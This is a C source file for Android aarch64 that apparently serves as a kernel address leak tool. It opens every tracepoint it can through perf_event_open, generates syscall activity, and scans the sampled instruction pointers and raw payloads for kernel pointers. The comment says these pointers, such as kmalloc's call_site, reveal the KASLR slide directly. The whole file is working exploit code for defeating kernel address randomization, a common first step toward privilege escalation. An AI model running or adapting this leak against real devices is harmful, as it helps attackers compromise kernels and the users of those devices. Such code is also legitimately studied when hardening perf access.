/* Enumerate openable tracepoints via perf_event_open and dump any 8-byte
 * raw-sample word that looks like a kernel address. Tracepoint payloads
 * such as kmalloc carry call_site = _RET_IP_, a kernel text pointer, which
 * yields the KASLR slide directly. Read-only.
 * Build: aarch64-linux-android33-clang -O2 -static -o perf_leak perf_leak.c */
#define _GNU_SOURCE
#include <linux/perf_event.h>
#include <sys/syscall.h>
#include <sys/mman.h>
#include <unistd.h>
#include <fcntl.h>
#include <string.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <errno.h>

#define RANGE_LO 0xffffff8000000000ULL
#define RANGE_HI 0xffffffc400000000ULL

static int open_tp(int id, int period)
{
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.type = PERF_TYPE_TRACEPOINT;
    attr.size = sizeof(attr);
    attr.config = (uint64_t)id;
    attr.sample_period = (uint64_t)period;
    attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_RAW;
    attr.disabled = 0;
    return (int)syscall(__NR_perf_event_open, &attr, 0, -1, -1, 0);
}

static void workload(void)
{
    for (int i = 0; i < 64; i++) {
        int fd = open("/proc/self/stat", O_RDONLY | O_CLOEXEC);
        if (fd >= 0) {
            char b[64];
            (void)read(fd, b, sizeof(b));
            close(fd);
        }
        int s = socket(AF_INET, SOCK_DGRAM, 0);
        if (s >= 0)
            close(s);
        (void)syscall(__NR_getpid);
    }
}

int main(int argc, char **argv)
{
    int iters = argc > 1 ? atoi(argv[1]) : 400;
    long pg = sysconf(_SC_PAGESIZE);
    int found = 0;
    for (int id = 1; id < 2048; id++) {
        int fd = open_tp(id, 1);
        if (fd < 0)
            continue;
        void *buf = mmap(NULL, pg * 9, PROT_READ | PROT_WRITE, MAP_SHARED,
                         fd, 0);
        if (buf == MAP_FAILED) {
            close(fd);
            continue;
        }
        for (int k = 0; k < iters; k++)
            workload();
        struct perf_event_mmap_page *meta = buf;
        char *data = (char *)buf + pg;
        uint64_t head = meta->data_head, tail = 0;
        int printed = 0;
        while (tail < head && printed < 6) {
            struct perf_event_header *h =
                (void *)(data + (tail % ((uint64_t)pg * 8)));
            if (h->size == 0 || tail + h->size > head)
                break;
            if (h->type == PERF_RECORD_SAMPLE) {
                char *p = (char *)h + sizeof(*h);
                uint64_t ip = *(uint64_t *)p;
                uint32_t rawsz = *(uint32_t *)(p + 8);
                char *raw = p + 12;
                if (ip >= RANGE_LO && ip < RANGE_HI) {
                    printf("IP id=%d ip=%016llx\n", id,
                           (unsigned long long)ip);
                    printed++;
                    found++;
                }
                for (uint32_t o = 0; o + 8 <= rawsz; o += 8) {
                    uint64_t v = *(uint64_t *)(raw + o);
                    if (v >= RANGE_LO && v < RANGE_HI) {
                        printf("RAW id=%d ip=%016llx off=%u v=%016llx\n", id,
                               (unsigned long long)ip, o,
                               (unsigned long long)v);
                        printed++;
                        found++;
                    }
                }
            }
            tail += h->size;
        }
        munmap(buf, pg * 9);
        close(fd);
        if (printed)
            fflush(stdout);
    }
    printf("done found=%d\n", found);
    return 0;
}
